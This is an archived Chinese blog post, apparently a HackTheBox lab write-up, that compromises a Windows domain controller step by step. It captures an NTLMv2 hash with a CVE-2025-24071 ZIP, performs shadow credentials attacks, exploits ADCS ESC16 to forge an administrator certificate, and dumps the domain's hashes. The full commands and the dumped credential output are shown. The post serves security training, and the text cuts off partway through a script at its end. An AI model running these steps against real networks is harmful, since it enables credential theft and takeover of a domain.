---
title: Machine - Fluffy
author: Z3n1th
blog_name: Z3n1th Blog
blog_url: https://z3n1th1.com/
source_url: https://z3n1th1.com/2025/05/machine-fluffy
published_at: '2025-05-29'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- HackTheBox
- Active Directory
- Windows
- ESC16
- CVE-2025-24071
- Shadow Credentials Attack
summary: 由于Final和一堆DDL延迟的一台机子
license: 版权归原作者所有
content_hash: sha256:8732e42d4555147d0668d36558603af3d2881f2373fe745cc59ed41496f9cd12
---

> **原文标题**：Machine - Fluffy
> **作者 / 博客**：Z3n1th（[Z3n1th Blog](https://z3n1th1.com/)）
> **原文链接**：<https://z3n1th1.com/2025/05/machine-fluffy>
> **发布日期**：2025-05-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

由于Final和一堆DDL延迟的一台机子

# Fluffy

```
As is common in real life Windows pentests, you will start the Fluffy box with credentials for the following account: j.fleischman / J0elTHEM4n1990!
```

## rustscan

```bash
rustscan -a 10.129.247.55 -u 1000 -r 1-65535 -- -A -sC -Pn

PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 127 (generic dns response: SERVFAIL)
| fingerprint-strings:
|   DNSVersionBindReqTCP:
|     version
|_    bind
88/tcp    open  kerberos-sec  syn-ack ttl 127 Microsoft Windows Kerberos (server time: 2025-05-25 10:23:50Z)
139/tcp   open  netbios-ssn   syn-ack ttl 127 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: fluffy.htb0., Site: Default-First-Site-Name)
|_ssl-date: 2025-05-25T10:25:40+00:00; +7h00m00s from scanner time.
| ssl-cert: Subject: commonName=DC01.fluffy.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.fluffy.htb
| Issuer: commonName=fluffy-DC01-CA/domainComponent=fluffy
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2025-04-17T16:04:17
| Not valid after:  2026-04-17T16:04:17
| MD5:   2765:a68f:4883:dc6d:0969:5d0d:3666:c880
| SHA-1: 72f3:1d5f:e6f3:b8ab:6b0e:dd77:5414:0d0c:abfe:e681
| -----BEGIN CERTIFICATE-----
| MIIGJzCCBQ+gAwIBAgITUAAAAAJKRwEaLBjVaAAAAAAAAjANBgkqhkiG9w0BAQsF
......
| 9r5Zuo/LdOGg/tqrZV8cNR/AusGMNslltUAYtK3HyjETE/REiQgwS9mBbQ==
|_-----END CERTIFICATE-----
445/tcp   open  microsoft-ds? syn-ack ttl 127
464/tcp   open  kpasswd5?     syn-ack ttl 127
593/tcp   open  ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: fluffy.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.fluffy.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.fluffy.htb
| Issuer: commonName=fluffy-DC01-CA/domainComponent=fluffy
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2025-04-17T16:04:17
| Not valid after:  2026-04-17T16:04:17
| MD5:   2765:a68f:4883:dc6d:0969:5d0d:3666:c880
| SHA-1: 72f3:1d5f:e6f3:b8ab:6b0e:dd77:5414:0d0c:abfe:e681
| -----BEGIN CERTIFICATE-----
| MIIGJzCCBQ+gAwIBAgITUAAAAAJKRwEaLBjVaAAAAAAAAjANBgkqhkiG9w0BAQsF
......
| 9r5Zuo/LdOGg/tqrZV8cNR/AusGMNslltUAYtK3HyjETE/REiQgwS9mBbQ==
|_-----END CERTIFICATE-----
|_ssl-date: 2025-05-25T10:25:39+00:00; +6h59m59s from scanner time.
3268/tcp  open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: fluffy.htb0., Site: Default-First-Site-Name)
|_ssl-date: 2025-05-25T10:25:40+00:00; +6h59m59s from scanner time.
| ssl-cert: Subject: commonName=DC01.fluffy.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.fluffy.htb
| Issuer: commonName=fluffy-DC01-CA/domainComponent=fluffy
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2025-04-17T16:04:17
| Not valid after:  2026-04-17T16:04:17
| MD5:   2765:a68f:4883:dc6d:0969:5d0d:3666:c880
| SHA-1: 72f3:1d5f:e6f3:b8ab:6b0e:dd77:5414:0d0c:abfe:e681
| -----BEGIN CERTIFICATE-----
| MIIGJzCCBQ+gAwIBAgITUAAAAAJKRwEaLBjVaAAAAAAAAjANBgkqhkiG9w0BAQsF
......
| 9r5Zuo/LdOGg/tqrZV8cNR/AusGMNslltUAYtK3HyjETE/REiQgwS9mBbQ==
|_-----END CERTIFICATE-----
3269/tcp  open  ssl/ldap      syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: fluffy.htb0., Site: Default-First-Site-Name)
|_ssl-date: 2025-05-25T10:25:39+00:00; +6h59m59s from scanner time.
| ssl-cert: Subject: commonName=DC01.fluffy.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.fluffy.htb
| Issuer: commonName=fluffy-DC01-CA/domainComponent=fluffy
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2025-04-17T16:04:17
| Not valid after:  2026-04-17T16:04:17
| MD5:   2765:a68f:4883:dc6d:0969:5d0d:3666:c880
| SHA-1: 72f3:1d5f:e6f3:b8ab:6b0e:dd77:5414:0d0c:abfe:e681
| -----BEGIN CERTIFICATE-----
| MIIGJzCCBQ+gAwIBAgITUAAAAAJKRwEaLBjVaAAAAAAAAjANBgkqhkiG9w0BAQsF
......
| 9r5Zuo/LdOGg/tqrZV8cNR/AusGMNslltUAYtK3HyjETE/REiQgwS9mBbQ==
|_-----END CERTIFICATE-----
5985/tcp  open  http          syn-ack ttl 127 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
49666/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49677/tcp open  ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
49678/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49685/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49698/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49711/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49733/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port53-TCP:V=7.95%I=7%D=5/25%Time=68328D4A%P=x86_64-pc-linux-gnu%r(DNSV
SF:ersionBindReqTCP,20,"\0\x1e\0\x06\x81\x02\0\x01\0\0\0\0\0\0\x07version\
SF:x04bind\0\0\x10\0\x03");
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2019|10 (97%)
OS CPE: cpe:/o:microsoft:windows_server_2019 cpe:/o:microsoft:windows_10
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
Aggressive OS guesses: Windows Server 2019 (97%), Microsoft Windows 10 1903 - 21H1 (91%)
No exact OS matches for host (test conditions non-ideal).
TCP/IP fingerprint:
SCAN(V=7.95%E=4%D=5/25%OT=53%CT=%CU=%PV=Y%DS=2%DC=T%G=N%TM=68328DB9%P=x86_64-pc-linux-gnu)
SEQ(SP=105%GCD=1%ISR=108%TI=I%II=I%TS=U)
SEQ(SP=108%GCD=1%ISR=10C%TI=RD%II=I%TS=U)
OPS(O1=M542NW8NNS%O2=M542NW8NNS%O3=M542NW8%O4=M542NW8NNS%O5=M542NW8NNS%O6=M542NNS)
WIN(W1=FFFF%W2=FFFF%W3=FFFF%W4=FFFF%W5=FFFF%W6=FF70)
ECN(R=Y%DF=Y%TG=80%W=FFFF%O=M542NW8NNS%CC=Y%Q=)
T1(R=Y%DF=Y%TG=80%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=N)
U1(R=N)
IE(R=Y%DFI=N%TG=80%CD=Z)

Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=264 (Good luck!)
IP ID Sequence Generation: Randomized
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time:
|   date: 2025-05-25T10:25:03
|_  start_date: N/A
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled and required
| p2p-conficker:
|   Checking for Conficker.C or higher...
|   Check 1 (port 61868/tcp): CLEAN (Timeout)
|   Check 2 (port 25140/tcp): CLEAN (Timeout)
|   Check 3 (port 60285/udp): CLEAN (Timeout)
|   Check 4 (port 40585/udp): CLEAN (Timeout)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
|_clock-skew: mean: 6h59m58s, deviation: 0s, median: 6h59m58s

TRACEROUTE (using port 53/tcp)
HOP RTT       ADDRESS
1   481.47 ms 10.10.16.1
2   481.58 ms 10.129.247.55
```

先写入一下 hosts 文件,发现 `SSL Certificate Issuer` 表明 ADCS 服务可能活跃,clock-skew 是需要我们去同步时间,首先我们用已知的账号密码进行枚举

## Enumerate

先枚举一下所有的用户

```bash
$ nxc ldap fluffy.htb -u  j.fleischman -p 'J0elTHEM4n1990!' --users | awk -F " " '{ print $5 }' | tail -n +5
Administrator
Guest
krbtgt
ca_svc
ldap_svc
p.agila
winrm_svc
j.coffey
j.fleischman
```

用 smb 的 rid-brute 也可以,就是自己再写一个 regex 批量提取就行

```bash
$ nxc smb fluffy.htb -u  j.fleischman -p 'J0elTHEM4n1990!' --rid-brute
SMB         10.129.247.55   445    DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:fluffy.htb) (signing:True) (SMBv1:False)
SMB         10.129.247.55   445    DC01             [+] fluffy.htb\j.fleischman:J0elTHEM4n1990!
SMB         10.129.247.55   445    DC01             498: FLUFFY\Enterprise Read-only Domain Controllers (SidTypeGroup)
SMB         10.129.247.55   445    DC01             500: FLUFFY\Administrator (SidTypeUser)
SMB         10.129.247.55   445    DC01             501: FLUFFY\Guest (SidTypeUser)
SMB         10.129.247.55   445    DC01             502: FLUFFY\krbtgt (SidTypeUser)
SMB         10.129.247.55   445    DC01             512: FLUFFY\Domain Admins (SidTypeGroup)
SMB         10.129.247.55   445    DC01             513: FLUFFY\Domain Users (SidTypeGroup)
SMB         10.129.247.55   445    DC01             514: FLUFFY\Domain Guests (SidTypeGroup)
SMB         10.129.247.55   445    DC01             515: FLUFFY\Domain Computers (SidTypeGroup)
SMB         10.129.247.55   445    DC01             516: FLUFFY\Domain Controllers (SidTypeGroup)
SMB         10.129.247.55   445    DC01             517: FLUFFY\Cert Publishers (SidTypeAlias)
SMB         10.129.247.55   445    DC01             518: FLUFFY\Schema Admins (SidTypeGroup)
SMB         10.129.247.55   445    DC01             519: FLUFFY\Enterprise Admins (SidTypeGroup)
SMB         10.129.247.55   445    DC01             520: FLUFFY\Group Policy Creator Owners (SidTypeGroup)
SMB         10.129.247.55   445    DC01             521: FLUFFY\Read-only Domain Controllers (SidTypeGroup)
SMB         10.129.247.55   445    DC01             522: FLUFFY\Cloneable Domain Controllers (SidTypeGroup)
SMB         10.129.247.55   445    DC01             525: FLUFFY\Protected Users (SidTypeGroup)
SMB         10.129.247.55   445    DC01             526: FLUFFY\Key Admins (SidTypeGroup)
SMB         10.129.247.55   445    DC01             527: FLUFFY\Enterprise Key Admins (SidTypeGroup)
SMB         10.129.247.55   445    DC01             553: FLUFFY\RAS and IAS Servers (SidTypeAlias)
SMB         10.129.247.55   445    DC01             571: FLUFFY\Allowed RODC Password Replication Group (SidTypeAlias)
SMB         10.129.247.55   445    DC01             572: FLUFFY\Denied RODC Password Replication Group (SidTypeAlias)
SMB         10.129.247.55   445    DC01             1000: FLUFFY\DC01$ (SidTypeUser)
SMB         10.129.247.55   445    DC01             1101: FLUFFY\DnsAdmins (SidTypeAlias)
SMB         10.129.247.55   445    DC01             1102: FLUFFY\DnsUpdateProxy (SidTypeGroup)
SMB         10.129.247.55   445    DC01             1103: FLUFFY\ca_svc (SidTypeUser)
SMB         10.129.247.55   445    DC01             1104: FLUFFY\ldap_svc (SidTypeUser)
SMB         10.129.247.55   445    DC01             1601: FLUFFY\p.agila (SidTypeUser)
SMB         10.129.247.55   445    DC01             1603: FLUFFY\winrm_svc (SidTypeUser)
SMB         10.129.247.55   445    DC01             1604: FLUFFY\Service Account Managers (SidTypeGroup)
SMB         10.129.247.55   445    DC01             1605: FLUFFY\j.coffey (SidTypeUser)
SMB         10.129.247.55   445    DC01             1606: FLUFFY\j.fleischman (SidTypeUser)
SMB         10.129.247.55   445    DC01             1607: FLUFFY\Service Accounts (SidTypeGroup)
```

![image.png](./images/01.webp)

```
FLUFFY\\([^\s]+)\s+\(SidTypeUser\)

FLUFFY\\:匹配前缀 FLUFFY\,\\是因为反斜杠需要转义
([^\s]+):匹配用户名(非空格的一串字符)
\s+:匹配任意空白(空格或制表符)
\(SidTypeUser\):匹配 (SidTypeUser),括号也需要转义
```

![image.png](./images/02.webp)

然后继续枚举一下 shares

```bash
$ nxc smb fluffy.htb -u  'j.fleischman' -p 'J0elTHEM4n1990!' --shares
SMB         10.129.248.227  445    DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:fluffy.htb) (signing:True) (SMBv1:False)
SMB         10.129.248.227  445    DC01             [+] fluffy.htb\j.fleischman:J0elTHEM4n1990!
SMB         10.129.248.227  445    DC01             [*] Enumerated shares
SMB         10.129.248.227  445    DC01             Share           Permissions     Remark
SMB         10.129.248.227  445    DC01             -----           -----------     ------
SMB         10.129.248.227  445    DC01             ADMIN$                          Remote Admin
SMB         10.129.248.227  445    DC01             C$                              Default share
SMB         10.129.248.227  445    DC01             IPC$            READ            Remote IPC
SMB         10.129.248.227  445    DC01             IT              READ,WRITE
SMB         10.129.248.227  445    DC01             NETLOGON        READ            Logon server share
SMB         10.129.248.227  445    DC01             SYSVOL          READ            Logon server share
```

发现对 IT 文件夹有读和写的权限于是我们访问一下

```bash
smbclient //dc01.fluffy.htb/IT -U 'fluffy.htb\j.fleischman%J0elTHEM4n1990!'

smb: \> dir
.                                   D        0  Tue May 27 07:07:08 2025
..                                  D        0  Tue May 27 07:07:08 2025
Everything-1.4.1.1026.x64           D        0  Fri Apr 18 23:08:44 2025
Everything-1.4.1.1026.x64.zip       A  1827464  Fri Apr 18 23:04:05 2025
KeePass-2.58                        D        0  Fri Apr 18 23:08:38 2025
KeePass-2.58.zip                    A  3225346  Fri Apr 18 23:03:17 2025
Upgrade_Notice.pdf                  A   169963  Sat May 17 22:31:07 2025

              5842943 blocks of size 4096. 1831886 blocks available
```

然后我们把这压缩包和 PDF 文件都下载一下(这里不建议用 get/mget 下载可能会报错超时),于是我们用 mount 的方法

```bash
sudo mount -t cifs //dc01.fluffy.htb/IT IT -o username='j.fleischman',password='J0elTHEM4n1990!',domain='fluffy.htb'

cp IT/KeePass-2.58.zip .
cp IT/Everything-1.4.1.1026.x64.zip .

sudo umount IT
```

简单看了下 PDF 的内容发现有一些 CVE(也可能是对后文做准备)

![image.png](./images/03.webp)

然后在 KeePass 的压缩包解压后发现在配置文件中启用了 `loadFromRemoteSources` 属性

```xml
<loadFromRemoteSources enabled="true" />
```

说明了运行时**允许从远程位置加载程序集 (DLL)**,包括 UNC (`\\attacker\share\malicious.dll`)和映射驱动器和 Web 路径,攻击路径就是当用户下载完压缩包解压运行 KeePass.exe 的时候然后会从远程位置加载恶意的 dll

然后上面的 PDF 里面有一个 [CVE-2025-24071](https://cti.monster/blog/2025/03/18/CVE-2025-24071.html) 看起来很眼熟(一个哥们在之前跟我说过挖到打算交 msrc 结果发现被人在一个月之前就交了的漏洞),该漏洞源于 Windows 资源管理器会自动处理 `.library-ms` 文件，这些文件基于 XML 用于定义库位置和搜索,当包含恶意 SMB 路径的恶意 `.library-ms` 文件被压缩在 RAR 或 ZIP 存档中并随后解压时 Windows 资源管理器会自动解析该文件以生成预览或索引元数据,那我们可以在恶意文件中把 `<simpleLocation>` 的 tag 指向我们控制的恶意 SMB 服务器然后我们就可以拿到 NTLMv2 hash

## Spoofing to get NTLMv2 Hash

然后我们去 github 下载 [POC](https://github.com/0x6rss/CVE-2025-24071_PoC) 然后去生成一个恶意的 ZIP

![image.png](./images/04.webp)

然后现在我们还是直接连接到 smb 服务器然后上传文件(这里我先把所有的压缩包都删掉避免干扰)

```bash
smbclient //dc01.fluffy.htb/IT -U 'fluffy.htb\j.fleischman%J0elTHEM4n1990!'

put exploit.zip
```

![image.png](./images/05.webp)

然后接下来我们拿到了 `p.agila` 的 hash,然后就去 crack 这个 hash

```
p.agila::FLUFFY:e05be33b9ce3a223:C747FC45E3D73D3C78E35A1F0E010717:010100000000000080776ECB7FD0DB019393625B7F2A0B320000000002000800560039003800350001001E00570049004E002D005A0048004600350039004B004B00320033005A00300004003400570049004E002D005A0048004600350039004B004B00320033005A0030002E0056003900380035002E004C004F00430041004C000300140056003900380035002E004C004F00430041004C000500140056003900380035002E004C004F00430041004C000700080080776ECB7FD0DB0106000400020000000800300030000000000000000100000000200000D82E611DDD6548C8A9E4BB453B877C8D082EBC53F4F565DDC400E94FB7F312E30A0010000000000000000000000000000000000009001E0063006900660073002F00310030002E00310030002E00310036002E0034000000000000000000
```

![image.png](./images/06.webp)

能得到密码为 `prometheusx-303`

## Collect DACL data with Bloodhound

```bash
faketime -f '+7h' bloodhound-ce-python -u 'j.fleischman' -p 'J0elTHEM4n1990!' -d 'fluffy.htb' -ns 10.129.118.253 --zip -c All -dc 'dc01.fluffy.htb'

faketime -f '+7h' bloodhound-ce-python -u 'p.agila' -p 'prometheusx-303' -d 'fluffy.htb' -ns 10.129.118.253 --zip -c All -dc 'dc01.fluffy.htb'
```

看 `p.agila` 用户能知道该用户对 `SERVICE ACCOUNTS` 组有 `GenericAll` 的权限

![image.png](./images/07.webp)

然后 `SERVICE ACCOUNTS` 组对下面三个账号都有 `GenericWrite` 权限,然后 `winrm_svc` 显而易见可以登录

![image.png](./images/08.webp)

那就可以把自己加进去 `SERVICE ACCOUNTS` 的组

```bash
python powerview.py p.agila:'prometheusx-303'@fluffy.htb
PV > Add-DomainGroupMember  -Identity  "SERVICE ACCOUNTS" -Members p.agila
```

![image.png](./images/09.webp)

## Shadow Credentials Attack

这里因为有 ADCS 于是可以用 `Shadow Credentials Attack`

```bash
faketime -f '+7h' certipy-ad shadow -account winrm_svc -u '[email protected]' -p 'prometheusx-303' -dc-ip 10.129.118.253 -target-ip "10.129.118.253" -target "dc01.fluffy.htb" auto

//33bd09dcd697600edf6b3a7af4875767
```

![image.png](./images/10.webp)

然后 bloodhound 一看该用户果然属于 `REMOTE MANAGEMENT USERS` 组那就直接 winrm 了

![image.png](./images/11.webp)

## Shell as winrm_svc in DC01

```bash
$ evil-winrm -i fluffy.htb -u winrm_svc -H '33bd09dcd697600edf6b3a7af4875767'
```

![image.png](./images/12.webp)

这里因为有 ADCS,然后我们可以尝试用 certipy 来找一下有没有可以利用的漏洞(certipy 最近更新了可以检测 ESC16 于是我们更新一下 certipy)

```bash
$ pipx upgrade certipy-ad
$ faketime -f '+7h' certipy find -u 'winrm_svc' -hashes '33bd09dcd697600edf6b3a7af4875767' -dc-ip 10.129.62.37 -target-ip "10.129.62.37" -target "DC01.fluffy.htb"
```

我们可以从 `Certificate Authorities` 看到只有 `Cert Publishers` 有权限申请证书

![image.png](./images/13.webp)

然后我们回到 Bloodhound 查看该组发现只有两个用户

![image.png](./images/14.webp)

然后都看到 `CA_SVC` 了(这个用户也是 `SERVICE ACCOUNTS` 组的成员),那就和上面一样可以打 `Shadow Credentials attack` 然后获取 hash

```bash
$ faketime -f '+7h' certipy shadow -account ca_svc -u '[email protected]' -p 'prometheusx-303' -dc-ip 10.129.62.37 -target-ip "10.129.62.37" -target "DC01.fluffy.htb" auto

//ca0f4f9e9eb8a092addf53bb03fc98c8
```

然后我们可以用这个用户再扫一次漏洞

```bash
$ faketime -f '+7h' certipy find -u 'ca_svc' -hashes 'ca0f4f9e9eb8a092addf53bb03fc98c8' -dc-ip 10.129.62.37 -target-ip "10.129.62.37" -target "DC01.fluffy.htb"
```

然后发现了存在 ESC16

![image.png](./images/15.webp)

然后我们可以在这篇[文章](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)了解一下 ESC16,要满足两个条件,第一个是当 `Disabled Extensions` 为 `1.3.6.1.4.1.311.25.2`

![image.png](./images/16.webp)

![image.png](./images/17.webp)

第二个条件是攻击者对可以申请证书的用户有 `GenericWrite` 的权限

![image.png](./images/18.webp)

那这里 `p.agila` 用户也满足

## Exploit ESC16

根据文章我们第一步需要修改 `ca_svc` 用户的 UPN 伪装成高权限用户

```bash
$ certipy account -u '[email protected]' -p 'prometheusx-303'  -dc-ip '10.129.17.209' -upn '[email protected]'  -user 'ca_svc' update
```

![image.png](./images/19.webp)

然后申请管理员的证书

```bash
$ faketime -f '+7h' certipy req -dc-ip '10.129.17.209' -u '[email protected]' -hashes 'ca0f4f9e9eb8a092addf53bb03fc98c8' -target '10.129.17.209' -ca 'fluffy-DC01-CA' -template 'User'
```

![image.png](./images/20.webp)

在申请之后然后我们再把 `ca_svc` 的 UPN 改回去

```bash
$ certipy account -u '[email protected]' -p 'prometheusx-303'  -dc-ip '10.129.17.209' -upn 'ca_svc'  -user 'ca_svc' update
```

![image.png](./images/21.webp)

然后就可以提交刚才申请管理员的证书了

```bash
$ faketime -f '+7h' certipy auth -pfx administrator.pfx -dc-ip '10.129.17.209'
```

![image.png](./images/22.webp)

拿到 hash 了就直接 pth 就行

```bash
$ evil-winrm -i 10.129.17.209 -u administrator -H "8da83a3fa618b6e3a00e93f676c92a6e"
```

![image.png](./images/23.webp)

```bash
$ impacket-secretsdump [email protected] -hashes ":8da83a3fa618b6e3a00e93f676c92a6e" -use-vss
Impacket v0.13.0.dev0+20250516.105908.a63c652 - Copyright Fortra, LLC and its affiliated companies

[*] Target system bootKey: 0xffa5608d6bd2811aaabfd47fbc3d1c37
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:8da83a3fa618b6e3a00e93f676c92a6e:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
[*] Dumping cached domain logon information (domain/username:hash)
[*] Dumping LSA Secrets
[*] $MACHINE.ACC
FLUFFY\DC01$:aes256-cts-hmac-sha1-96:34b5e3f67441a6c19509cb966b9e5392e48257ff5058e7a22a4282fe822a5751
FLUFFY\DC01$:aes128-cts-hmac-sha1-96:19a1dd430a92c3568f04814342d8e486
FLUFFY\DC01$:des-cbc-md5:ec13a85edf688a85
FLUFFY\DC01$:plain_password_hex:c051a2b56dd8422b09fcc441e1bfaf0a5f0fe659a1634184e7dd6849da03747cad2050bd71e55da3e979245cb872106b52367ac876380294db669d308655c9f8f72b71ea10b4cc90199e1a059645dad4e77b3b982de60b7a59af8d4261b0077be1890caf3aa7e6290dcbc0c443f81bc6124cdef4e26472b3a5c8bcd8fc666b876709496e61a026559328d19db45819e69695bbafda526692513d2457e98de68b9473b08ed96e1d50b06dc53c6e58a595feebd6568a2a75811a5456336f40ede98c2996a0360a618d492e112a905235641126ad3234d68a920c0cd9439b4bd7203d28a1ad4d2ebdbe484d47836735b4cb
FLUFFY\DC01$:aad3b435b51404eeaad3b435b51404ee:7a9950c26fe9c3cbfe5b9ceaa21c9bfd:::
[*] DefaultPassword
p.agila:prometheusx-303
[*] DPAPI_SYSTEM
dpapi_machinekey:0x50f64bc1be95364da6cc33deca194d9b827c4846
dpapi_userkey:0xe410025a604608d81064e274f6eb46cba458ebd5
[*] NL$KM
 0000   0B 4A EC B4 04 86 59 99  A3 11 64 45 1D F8 EF E0   .J....Y...dE....
 0010   74 E0 BB 5A 07 EA AD B9  63 4D AB 03 B5 0F 69 3D   t..Z....cM....i=
 0020   C5 C2 F8 4E F0 EC EC B6  28 A2 59 AB BA 2B F0 A2   ...N....(.Y..+..
 0030   57 89 D1 62 FA 69 04 2A  31 57 54 5A FB B0 2A 18   W..b.i.*1WTZ..*.
NL$KM:0b4aecb404865999a31164451df8efe074e0bb5a07eaadb9634dab03b50f693dc5c2f84ef0ececb628a259abba2bf0a25789d162fa69042a3157545afbb02a18
[*] Searching for NTDS.dit
[*] Registry says NTDS.dit is at C:\Windows\NTDS\ntds.dit. Calling vssadmin to get a copy. This might take some time
[*] Using smbexec method for remote execution
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Searching for pekList, be patient
[*] PEK # 0 found and decrypted: 8ca25a3f676741c63bb944b06ded3893
[*] Reading and decrypting hashes from \\10.129.17.209\ADMIN$\Temp\YliCOKYy.tmp
Administrator:500:aad3b435b51404eeaad3b435b51404ee:8da83a3fa618b6e3a00e93f676c92a6e:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DC01$:1000:aad3b435b51404eeaad3b435b51404ee:7a9950c26fe9c3cbfe5b9ceaa21c9bfd:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:9c3442d41139f13bd02f0695d56362b9:::
fluffy.htb\ca_svc:1103:aad3b435b51404eeaad3b435b51404ee:ca0f4f9e9eb8a092addf53bb03fc98c8:::
fluffy.htb\ldap_svc:1104:aad3b435b51404eeaad3b435b51404ee:22151d74ba3de931a352cba1f9393a37:::
fluffy.htb\p.agila:1601:aad3b435b51404eeaad3b435b51404ee:a51fede5012110e9a65bd3f470513867:::
fluffy.htb\winrm_svc:1603:aad3b435b51404eeaad3b435b51404ee:33bd09dcd697600edf6b3a7af4875767:::
fluffy.htb\j.coffey:1605:aad3b435b51404eeaad3b435b51404ee:dff933046fa0943ac993d35a054235e3:::
fluffy.htb\j.fleischman:1606:aad3b435b51404eeaad3b435b51404ee:10842ead8d1d060a2de1394e4b2ea460:::
[*] Kerberos keys from \\10.129.17.209\ADMIN$\Temp\YliCOKYy.tmp
Administrator:aes256-cts-hmac-sha1-96:d79b7fb71c2fc3c913fb59a3ac7c19c16c6637783c2a3bafe87723e90e99d2d2
Administrator:aes128-cts-hmac-sha1-96:72330cfd187d8ced05afda3d9a9fefea
Administrator:des-cbc-md5:403ec8b9e6b0d031
DC01$:aes256-cts-hmac-sha1-96:34b5e3f67441a6c19509cb966b9e5392e48257ff5058e7a22a4282fe822a5751
DC01$:aes128-cts-hmac-sha1-96:19a1dd430a92c3568f04814342d8e486
DC01$:des-cbc-md5:b94a2fb0ef98614a
krbtgt:aes256-cts-hmac-sha1-96:bce1e1f6f529302071ea37bafc49764526db568a7808a0ed55313eeb86dce183
krbtgt:aes128-cts-hmac-sha1-96:c85fbebccd28b736047f75a96714374b
krbtgt:des-cbc-md5:b558703707f27a62
fluffy.htb\ca_svc:aes256-cts-hmac-sha1-96:8dad02a4db02f3ffb213195a04743c404aed41c128b2953160c4cbe04d71c51b
fluffy.htb\ca_svc:aes128-cts-hmac-sha1-96:0ea0cae5076362a19f909b53d96217eb
fluffy.htb\ca_svc:des-cbc-md5:89c8f802b6dcd3a1
fluffy.htb\ldap_svc:aes256-cts-hmac-sha1-96:f6bf787afe770c155767769caf708f9a38a877da0bf5a248b7f35eacec44395c
fluffy.htb\ldap_svc:aes128-cts-hmac-sha1-96:192716f566e02696ff9bb68eb7b31635
fluffy.htb\ldap_svc:des-cbc-md5:07b93b58ba3b6b58
fluffy.htb\p.agila:aes256-cts-hmac-sha1-96:d406a2be082d99748731aa06db12082be1ba82b785e9034b4c8c9bbee6ea9c81
fluffy.htb\p.agila:aes128-cts-hmac-sha1-96:3432d6e28d562b56b79724e8dd140902
fluffy.htb\p.agila:des-cbc-md5:94974cb649986192
fluffy.htb\winrm_svc:aes256-cts-hmac-sha1-96:d39116a2e57c08e6a11efd0d8bb095057757cbe33ef8071b5a2941ae7ffd6361
fluffy.htb\winrm_svc:aes128-cts-hmac-sha1-96:49f7be01bda911e219aa563d2b8b6c2b
fluffy.htb\winrm_svc:des-cbc-md5:5d7320d6866162bf
fluffy.htb\j.coffey:aes256-cts-hmac-sha1-96:6a75e552c557c6d62998edc7886e71a6c00194fffe5a745551bda945afce7bcc
fluffy.htb\j.coffey:aes128-cts-hmac-sha1-96:4ce6fb38d69657c43b83f77cfa57bbde
fluffy.htb\j.coffey:des-cbc-md5:83b685084f34ea04
fluffy.htb\j.fleischman:aes256-cts-hmac-sha1-96:e63c60e41f7f45687527fb9042d668272b7695c6478d3fa11f4c729fa7349b6b
fluffy.htb\j.fleischman:aes128-cts-hmac-sha1-96:dc9450b2c85e8c35f2be9e9fb9b2bbe1
fluffy.htb\j.fleischman:des-cbc-md5:760e31b00d20cd9e
[*] Cleaning up...
```

然后 `p.agila` 的文档文件夹中有一个脚本

```powershell
# Set your target folder
$folderPath = "C:\IT"

# List of ZIPs and folders to keep
$keepZips = @("KeePass-2.58.zip", "Everything-1.4.1.1026.x64.zip")
